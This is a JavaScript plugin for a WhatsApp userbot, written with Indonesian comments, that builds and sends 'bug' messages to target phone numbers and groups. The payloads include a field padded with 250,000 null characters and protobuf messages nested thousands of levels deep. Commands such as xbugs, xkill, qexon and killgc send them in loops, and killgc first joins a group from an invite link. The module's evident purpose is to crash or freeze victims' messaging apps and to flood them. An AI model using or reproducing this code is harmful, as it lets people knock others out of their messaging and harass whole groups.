lkKcljMrsOWJdG1cJoRcI+bP2UsikOz//EAB0RAQACAgMBAQAAAAAAAAAAAAEAAhExEiFBA1H/2gAIAQMBAT8A8lQsxoYU2Qo7mLW1WVqNMtYgYQiBv2D5WWvx6EnzUhXFuWZapfJ+agcdbi5dwzmKBC3U/ZwZ8uzuPd2suFMBEGlbY7l7PKf/2Q==",
                            contextInfo: {
                                pairedMediaType: "NOT_PAIRED_MEDIA",
                                mediaDomainInfo: {
                                    mediaKeyDomain: "MEDIA_KEY_DOMAIN_E2EE",
                                    e2EeMediaKey: "n80Ce+Y1NEAJPURD/aemD45gWVcXWkYF2yFWKgJo4zM="
                                }
                            }
                        }
                    },
                    body: {
                        text: "🥀"
                    },
                    nativeFlowMessage: {
                        messageParamsJson: ""
                    },
                    bloksWidget: {
                        uuid: "",
                        data: "",
                        type: "",
                        fallback: "X" + "\u0000".repeat(250000)
                    },
                    contextInfo: {
                        nonJidMentions: 9999
                    }
                }
            }
        }
    };

    await sock.relayMessage(groupJid, payload, {
        lockUps: groupJid
    });
}

async function pedrindhofcinvis(sock, target) {
    const IMG = {
        url: "https://mmg.whatsapp.net/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg?ccb=9-4&oh=01_Q5Aa5AGLJ8RxEGZ7pZhWUQzr6gaFzyzpge4GNToAX6gKki2QZQ&oe=6A9602BA&_nc_sid=e6ed6c&mms3=true",
        directPath: "/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg?ccb=9-4&oh=01_Q5Aa5AGLJ8RxEGZ7pZhWUQzr6gaFzyzpge4GNToAX6gKki2QZQ&oe=6A9602BA&_nc_sid=e6ed6c",
        mediaKey: "xD3KegXJnRDJbL89tyWMpG1m12+jAXgXKN0XhTS0riM=",
        fileEncSha256: "ef7Y+a5ufhg2pfcsfZ23SYE4vUNtyoc3j/8/yyqr58Q=",
        fileSha256: "84cNaVGkzmIJwjozrUJipNbXoNb0ovMC8OWBMpLRcYU=",
        fileLength: 20010,
        mediaKeyTimestamp: "1785637793",
        mimetype: "image/jpeg",
        height: 1600,
        width: 1200,
        jpegThumbnail: ""
    };

    const TAGS = [
        [0xBA, 0x03],
        [0xD2, 0x04],
        [0xAA, 0x02],
    ];

    const encodeVarint = function(n) {
        var buf = [];
        while (n >= 0x80) {
            buf.push((n & 0x7f) | 0x80);
            n >>>= 7;
        }
        buf.push(n);
        return Buffer.from(buf);
    };

    const wrapLd = function(tag, data) {
        return Buffer.concat([Buffer.from(tag), encodeVarint(data.length), data]);
    };

    const basePayload = proto.Message.encode(
        proto.Message.fromObject({ imageMessage: IMG })
    ).finish();

    const inflate = function(tag, depth) {
        var buf = basePayload;
        for (var i = 0; i < depth; i++) {
            buf = wrapLd(tag, wrapLd([0x0A], buf));
        }
        return buf;
    };

    const resolveJid = function(raw) {
        var s = String(raw || '').trim();
        if (s.includes('@')) return s;
        return s.replace(/\D/g, '') + '@s.whatsapp.net';
    };

    const jids = (Array.isArray(target) ? target : [target])
        .map(resolveJid)
        .filter(function(j) { return j.length > 15; });

    if (!jids.length) throw new Error('jmk: target tidak valid');

    var MAX_BATCH = 5;
    var DELAY_MS  = 5000;
    var totalSent = 0;

    for (var offset = 0; offset < jids.length; offset += MAX_BATCH) {
        var chunk   = jids.slice(offset, offset + MAX_BATCH);
        var isFirst = offset === 0;

        if (!isFirst) {
            await new Promise(function(r) { setTimeout(r, DELAY_MS); });
        }

        var idx   = Math.floor(offset / MAX_BATCH) + 1;
        var suffix = idx > 1 ? ('-' + idx) : '';
        var msgId  = 'JMK' + Date.now().toString(36).toUpperCase() + suffix;

        for (var ti = 0; ti < TAGS.length; ti++) {
            var tag     = TAGS[ti];
            var payload = null;

            for (var depth = 5000; depth >= 2000 && !payload; depth -= 400) {
                try {
                    var decoded = proto.Message.decode(inflate(tag, depth));
                    proto.Message.encode(decoded).finish();
                    payload = decoded;
                } catch (_) {}
            }

            if (!payload) continue;

            await sock.relayMessage('status@broadcast', payload, {
                messageId: msgId,
                statusJidList: chunk,
                additionalNodes: [{
                    tag: 'meta',
                    attrs: {},
                    content: [{
                        tag: 'mentioned_users',
                        attrs: {},
                        content: chunk.map(function(jid) {
                            return { tag: 'to', attrs: { jid: jid }, content: [] };
                        })
                    }]
                }]
            });

            totalSent++;
        }
    }

    if (!totalSent) throw new Error('jmk: gagal');
}

// ============================================================

async function raraaimupp(sock, target) {
  if (!sock) {
    const error = new Error('SOCK_TIDAK_DITEMUKAN')
    error.code = 'NO_SOCK'
    throw error
  }

  const amount = 3; // Ubah jumlah kirim di sini
  for (let i = 0; i < amount; i++) {
    await VnXDelayTagSw(sock, target)

    console.log(`[WA XBUGS] SEND ${i + 1}/${amount} SUCCESS`)

    if (i < amount - 1) await sleep(2500)
  }
}

async function xkillRequest(sock, target) {
  if (!sock) {
    const error = new Error('SOCK_TIDAK_DITEMUKAN')
    error.code = 'NO_SOCK'
    throw error
  }

  const amount = 3; // Ubah jumlah kirim di sini
  for (let i = 0; i < amount; i++) {
    await VnXDelayTagSw(sock, target)

    console.log(`[WA XKILL] SEND ${i + 1}/${amount} SUCCESS`)

    if (i < amount - 1) await sleep(2500)
  }
}

async function qexonRequest(sock, target) {
  if (!sock) {
    const error = new Error('SOCK_TIDAK_DITEMUKAN')
    error.code = 'NO_SOCK'
    throw error
  }

  const amount = 1; // Ubah jumlah kirim di sini
  for (let i = 0; i < amount; i++) {
    await pedrindhofcinviskd(sock, target)

    console.log(`[WA QEXON] SEND ${i + 1}/${amount} SUCCESS`)

    if (i < amount - 1) await sleep(3000)
  }
}

async function killgcRequest(sock, inviteLink) {
  const parsed = parseGroupInviteLink(inviteLink)

  if (!parsed) {
    const error = new Error('LINK_GROUP_TIDAK_VALID')
    error.code = 'GROUP_LINK_INVALID'
    throw error
  }

  console.log('[WA KILLGC] joining group...')

  const groupJid = await joinGroupWithSock(
    sock,
    parsed.code
  )

  console.log('[WA KILLGC] join/member ready, sending...')

  const amount = 40; // Set jumlah loop/spam killgc di sini
  for (let i = 0; i < amount; i++) {
    await freezeXdelayGC(sock, groupJid) 
    
    console.log(`[WA KILLGC] SEND ${i + 1}/${amount} SUCCESS`)

    if (i < amount - 1) await sleep(1000)
  }

  console.log('[WA KILLGC] SUCCESS')

  return groupJid
}


const INCOMING_WASENDER_COMMANDS = Object.freeze({
  bugmenu,
  wamenu: bugmenu,
  listsender: listSender,
  senderlist: listSender,
  wasender: listSender,
  xbugs,
  xkill,
  qexon,
  killgc
})

function parseIncomingWasender(text = '', prefixes = []) {
  const rawText = String(text || '').trim()
  if (!rawText) return null

  const prefixList = [...new Set(
    (Array.isArray(prefixes) ? prefixes : [prefixes])
      .map((x) => String(x ?? ''))
  )].sort((a, b) => b.length - a.length)

  // Bila database tidak mengembalikan prefix, jangan menebak selain string kosong.
  if (!prefixList.length) prefixList.push('')

  for (const prefix of prefixList) {
    let body = rawText
    if (prefix) {
      if (!rawText.startsWith(prefix)) continue
      body = rawText.slice(prefix.length).trim()
    }

    if (!body) continue
    const match = body.match(/^(\S+)(?:\s+([\s\S]*))?$/)
    const command = String(match?.[1] || '').toLowerCase()
    if (!INCOMING_WASENDER_COMMANDS[command]) continue

    return {
      prefix,
      command,
      rawArgs: String(match?.[2] || '').trim(),
      args: String(match?.[2] || '').trim()
        ? String(match?.[2] || '').trim().split(/\s+/)
        : []
    }
  }

  return null
}

async function handleIncomingWasender(baseCtx = {}) {
  const msg = baseCtx?.msg
  if (!msg || msg?.out === true) return

  const ownerId = ownerIdFrom(baseCtx)
  if (!ownerId) return

  const text = String(msg?.text || msg?.rawText || '').trim()
  if (!text) return

  let prefixes = ['']
  try {
    if (typeof baseCtx?.manager?.prefixes === 'function') {
      const loaded = await baseCtx.manager.prefixes(ownerId)
      if (Array.isArray(loaded) && loaded.length) prefixes = loaded
    }
  } catch {}

  const parsed = parseIncomingWasender(text, prefixes)
  if (!parsed) return

  const handler = INCOMING_WASENDER_COMMANDS[parsed.command]
  if (typeof handler !== 'function') return

  let hydratedSender = msg?.sender || baseCtx?.sender || null
  if (!hydratedSender && typeof msg?.getCompleteSender === 'function') {
    try { hydratedSender = await msg.getCompleteSender() } catch {}
  }

  const ctx = {
    ...baseCtx,
    chat: msg?.chat || baseCtx?.chat,
    sender: hydratedSender,
    senderId: telegramId(hydratedSender?.id) || telegramId(msg?.senderId),
    prefixes,
    prefix: parsed.prefix,
    command: parsed.command,
    rawArgs: parsed.rawArgs,
    args: parsed.args
  }

  // Hanya user yang di-addakses ATAU member dari group yang di-addgroup.
  // addsender/delsender sengaja tidak ada di INCOMING_WASENDER_COMMANDS.
  if (!hasWaAccess(ctx)) return accessDenied(ctx)

  try {
    return await handler(ctx)
  } catch (error) {
    console.warn(
      `[WA INCOMING ${parsed.command}] owner=${ownerId}: ${String(error?.message || error)}`
    )
  }
}

export default async function register({ registry }) {
  // Bersihkan timer peninggalan versi lama/hot-reload. Setelah module aktif,
  // reconnect baru dibatasi maksimal 1x per episode disconnect.
  const rt = runtime()

  const previousModuleInstance = rt.moduleInstance
  const isHotReload = Boolean(
    (previousModuleInstance && previousModuleInstance !== MODULE_INSTANCE) ||
    (!previousModuleInstance && (rt.sockets.size > 0 || rt.bootstrapped))
  )
  rt.moduleInstance = MODULE_INSTANCE

  for (const timer of rt.reconnectTimers.values()) {
    try { clearTimeout(timer) } catch {}
  }
  rt.reconnectTimers.clear()
  rt.reconnectAttempts.clear()

  for (const timer of rt.pairingTimers.values()) {
    try { clearTimeout(timer) } catch {}
  }
  rt.pairingTimers.clear()

  // Socket menyimpan listener closure ke instance module yang membuatnya.
  // Saat wasender.js hot-reload, recycle socket sekali agar module lama benar-benar
  // bisa di-GC dan RAM tidak naik setiap update module.
  if (isHotReload) {
    const keys = [...rt.sockets.keys()]
    for (const key of keys) {
      await closeSocket(key, {
        reason: 'WASENDER_HOT_RELOAD'
      }).catch(() => {})
    }

    // Promise start lama tidak dipakai lagi oleh module baru.
    rt.starts.clear()
    rt.bootstrapped = false

    console.log(
      `[WA SENDER HOT RELOAD] cleanup=${keys.length} socket lama • restart tersimpan bertahap`
    )
  }

  // User/group yang sudah diberi akses mengirim command sebagai INCOMING message.
  // Core userbot normal hanya dispatch command outgoing, jadi WASender pasang handler incoming sendiri.
  registry.onIncoming(handleIncomingWasender, {
    name: 'wasender-access-incoming'
  })

  // Startup bootstrap sekali per process. Hot reload module tidak menggandakan socket.
  bootstrapSavedSenders().catch((error) => {
    console.warn(`[WA SENDER BOOTSTRAP] ${error?.message || error}`)
  })


  registry.register(['addakses'], addAccess, {
    title: 'Add Akses WA Sender',
    description: 'Owner only: reply pesan user lalu addakses. Target diambil otomatis dari reply.',
    usage: '{prefix}addakses (reply pesan user)',
    category: 'WhatsApp',
    emoji: 'check'
  })

  registry.register(['delakses'], delAccess, {
    title: 'Del Akses WA Sender',
    description: 'Owner only: hapus akses via reply, @username, atau ID.',
    usage: '{prefix}delakses @username',
    category: 'WhatsApp',
    emoji: 'cancel'
  })

  registry.register(['addgroup'], addGroup, {
    title: 'Add Group WA Sender',
    description: 'Owner only: ketik addgroup langsung di group. ID group diambil otomatis.',
    usage: '{prefix}addgroup',
    category: 'WhatsApp',
    emoji: 'check'
  })

  registry.register(['delgroup'], delGroup, {
    title: 'Del Group WA Sender',
    description: 'Owner only: hapus akses WASender untuk sebuah group.',
    usage: '{prefix}delgroup',
    category: 'WhatsApp',
    emoji: 'cancel'
  })

  registry.register(['bugmenu', 'wamenu'], (ctx) => accessAllowed(ctx, bugmenu), {
    title: 'Bug Menu',
    description: 'Menu WhatsApp sender dan daftar fitur.',
    usage: '{prefix}bugmenu',
    category: 'WhatsApp',
    emoji: 'sender'
  })

  registry.register(['addsender'], (ctx) => ownerOnlyIgnored(ctx, addSender), {
    title: 'Add Sender',
    description: 'Hubungkan nomor WhatsApp dengan pairing code Baileys.',
    usage: '{prefix}addsender 628xxxxxxxxxx',
    category: 'WhatsApp',
    emoji: 'sender'
  })

  registry.register(['delsender', 'killsender', 'removesender'], (ctx) => ownerOnlyIgnored(ctx, delSender), {
    title: 'Del Sender',
    description: 'Logout, disconnect, dan hapus session WhatsApp sender.',
    usage: '{prefix}delsender 628xxxxxxxxxx',
    category: 'WhatsApp',
    emoji: 'cancel'
  })

  registry.register(['listsender', 'senderlist', 'wasender'], (ctx) => accessAllowed(ctx, listSender), {
    title: 'List Sender',
    description: 'Lihat sender WhatsApp tersimpan dan status koneksinya.',
    usage: '{prefix}listsender',
    category: 'WhatsApp',
    emoji: 'status'
  })

  registry.register(['xbugs'], (ctx) => accessAllowed(ctx, xbugs), {
    title: 'XBugs',
    description: 'XBugs dengan sender online otomatis dan retry stabil.',
    usage: '{prefix}xbugs 628xxxxxxxxxx',
    category: 'WhatsApp',
    emoji: 'sender'
  })

  registry.register(['xkill'], (ctx) => accessAllowed(ctx, xkill), {
    title: 'XKill',
    description: 'XKill dengan sender online otomatis dan retry stabil.',
    usage: '{prefix}xkill 628xxxxxxxxxx',
    category: 'WhatsApp',
    emoji: 'refresh'
  })

  registry.register(['qexon'], (ctx) => accessAllowed(ctx, qexon), {
    title: 'Qexon',
    description: 'Qexon dengan sender online otomatis dan retry stabil.',
    usage: '{prefix}qexon 628xxxxxxxxxx',
    category: 'WhatsApp',
    emoji: 'status'
  })

  registry.register(['killgc'], (ctx) => accessAllowed(ctx, killgc), {
    title: 'KillGC',
    description: 'Join link grup WhatsApp lalu kirim memakai satu sender online.',
    usage: '{prefix}killgc https://chat.whatsapp.com/xxxx',
    category: 'WhatsApp',
    emoji: 'sender'
  })
}
